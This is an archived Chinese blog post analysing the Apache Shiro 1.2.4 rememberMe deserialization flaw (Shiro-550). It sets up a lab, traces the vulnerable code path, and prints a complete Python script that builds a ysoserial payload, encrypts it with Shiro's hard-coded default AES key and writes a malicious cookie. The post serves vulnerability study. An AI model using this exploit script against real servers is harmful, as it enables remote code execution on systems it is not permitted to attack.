---
title: Shiro rememberMe 反序列化分析 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/shiro-rememberme-rce
published_at: '2020-04-29'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Java
- shiro
- 反序列化
summary: 分析 首先要知道shiro是一个用来做身份验证的框架，其原理是基于servlet的filter进行的。在web.xml中定义了ShiroFilter，作用范围是当前目录下所有的url。
license: 版权归原作者所有
content_hash: sha256:55a545b68ec5e95c4e97d966918b9631e3c6ed8ec33753e8406f3c07f4854908
---

> **原文标题**：Shiro rememberMe 反序列化分析 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/shiro-rememberme-rce>
> **发布日期**：2020-04-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# Shiro rememberMe 反序列化分析

分析 首先要知道shiro是一个用来做身份验证的框架，其原理是基于servlet的filter进行的。在web.xml中定义了ShiroFilter，作用范围是当前目录下所有的url。

Y4er2020年4月29日3 分钟阅读

[#Java](/tags/Java/)[#shiro](/tags/shiro/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

文章目录

[复现](#复现)[分析](#分析)[总结](#总结)[参考](#参考)

Shiro 550

## 复现

```bash
git clone https://github.com/apache/shiro.git
git checkout shiro-root-1.2.4
```

然后导入maven项目之后，在`samples/web/pom.xml`配置jstl版本和反序列化用到的gadget链依赖。

```xml
<properties>
    <maven.compiler.source>1.6</maven.compiler.source>
    <maven.compiler.target>1.6</maven.compiler.target>
</properties>
<dependency>
    <groupId>javax.servlet</groupId>
    <artifactId>jstl</artifactId>
    <!-- 配置版本 -->
    <version>1.2</version>
    <scope>runtime</scope>
</dependency>
<!-- 依赖cc链 -->
<dependency>
    <groupId>org.apache.commons</groupId>
    <artifactId>commons-collections4</artifactId>
    <version>4.0</version>
</dependency>
```

如果你爆了toolchains相关的错误，就在`C:\Users\username\.m2\toolchains.xml`配置toolchains

```xml
<?xml version="1.0" encoding="UTF8"?>
<toolchains>
    <toolchain>
        <type>jdk</type>
        <provides>
            <version>1.6</version>
            <vendor>sun</vendor>
        </provides>
        <configuration>
            <jdkHome>C:\Program Files\Java\jdk1.8.0_181</jdkHome>
        </configuration>
    </toolchain>
</toolchains>
```

maven package之后将war包放到tomcat7下部署，运行之后就是这样

![image.png](./images/01.webp)

使用[shiro_tool.jar](https://github.com/wyzxxz/shiro_rce)复现:

![image.png](./images/02.webp)

也可以使用python脚本

```python
import sys
import base64
import uuid
from random import Random
import subprocess
from Crypto.Cipher import AES

def encode_rememberme(payload,command):
    popen = subprocess.Popen(['java', '-jar', '../ysoserial/ysoserial-0.0.6-SNAPSHOT-all.jar', payload, command], stdout=subprocess.PIPE)
    BS   = AES.block_size
    pad = lambda s: s + ((BS - len(s) % BS) * chr(BS - len(s) % BS)).encode()
    key = "kPH+bIxk5D2deZiIxcaaaA=="
    mode =  AES.MODE_CBC
    #iv   =  base64.b64decode(rememberMe)[:16]
    iv = uuid.uuid4().bytes
    print(iv)
    encryptor = AES.new(base64.b64decode(key), mode, iv)
    file_body = pad(popen.stdout.read())
    base64_ciphertext = base64.b64encode(iv + encryptor.encrypt(file_body))
    return base64_ciphertext

if __name__ == '__main__':
    print(sys.argv[1],sys.argv[2])
    payload = encode_rememberme(sys.argv[1],sys.argv[2])
    with open("payload.cookie", "w") as fpw:
        print("rememberMe={}".format(payload.decode()), file=fpw)
```

将文件中的贴到cookie中请求即可。

## 分析

首先要知道shiro是一个用来做身份验证的框架，其原理是基于servlet的filter进行的。在web.xml中定义了ShiroFilter，作用范围是当前目录下所有的url

![image.png](./images/03.webp)

cookie的处理在`CookieRememberMeManager`类，继承了`AbstractRememberMeManager`，在`AbstractRememberMeManager`中硬编码了加密密钥`DEFAULT_CIPHER_KEY_BYTES`

![image.png](./images/04.webp)

加密方式为AES对称加密，AES有了密钥还需要加密算法和初始化向量IV，`AbstractRememberMeManager`中加密函数调用了CipherService接口，实现其方法的是JcaCipherService类

![image.png](./images/05.webp)

在该类的encrypt()中发现IV自动生成，长度16个字节

![image.png](./images/06.webp)

并且加密模式为CBC

![image.png](./images/07.webp)

在encrypt中会先将IV写入

![image.png](./images/08.webp)

所以我们直接读原始cookie前16个字节获取。

最后一点就是在encrypt()中字节数组serialized在何处序列化和反序列化的？

serialized在convertPrincipalsToBytes()被赋值

![image.png](./images/09.webp)

可以看到是一个PrincipalCollection对象，而PrincipalCollection是一个接口，其实现类

![image.png](./images/10.webp)

仅有SimplePrincipalCollection实现了readObject，这也是反序列化的入口，但是在哪触发的？

在`org.apache.shiro.mgt.AbstractRememberMeManager#deserialize`中一步步跟进

![image.png](./images/11.webp)

最终找到了`org.apache.shiro.io.DefaultSerializer#deserialize`

![image.png](./images/12.webp)

到此为止

## 总结

因为AES硬编码的问题导致的RCE，自己对于加密与解密不是很了解，这方面有待学习。

## 参考

1. <https://xz.aliyun.com/t/6493>
2. <https://xz.aliyun.com/t/7207>
3. <https://paper.seebug.org/shiro-rememberme-1-2-4/>
4. <https://issues.apache.org/jira/browse/SHIRO-550>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Java 表达式注入**](/posts/java-expression-injection/)

[下一篇 →**正则写配置文件常见的漏洞**](/posts/php-preg-replace-getshell/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月12日4 分钟阅读

## [VMware vROPS 文件读取到反序列化RCE](/posts/vmware-vrops-fileread-to-rce/)

配置调试 修改/opt/vmware/etc/vmware-vcops-firewall.conf配置文件，修改加上自己的端口然后vmware-vcops-firewall restart开防火墙。

[#vROPS](/tags/vROPS/)[#RCE](/tags/RCE/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)

[→](/posts/vmware-vrops-fileread-to-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年9月20日5 分钟阅读

## [fastjson 1.2.80 漏洞分析](/posts/fastjson-1280/)

回顾fastjson历史漏洞 fastjson1.2.47是通过MiscCodec向白名单缓存中put任意类。

[#Java](/tags/Java/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

[→](/posts/fastjson-1280/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年9月30日14 分钟阅读

## [Java Agent实现反序列化注入内存shell](/posts/javaagent-tomcat-memshell/)

本文将要讲解的是通过Java agent拦截修改关键类的字节码，最大程度实现一套代码通用注入内存shell。

[#shell](/tags/shell/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)[#Agent](/tags/Agent/)[#内存马](/tags/%E5%86%85%E5%AD%98%E9%A9%AC/)

[→](/posts/javaagent-tomcat-memshell/)
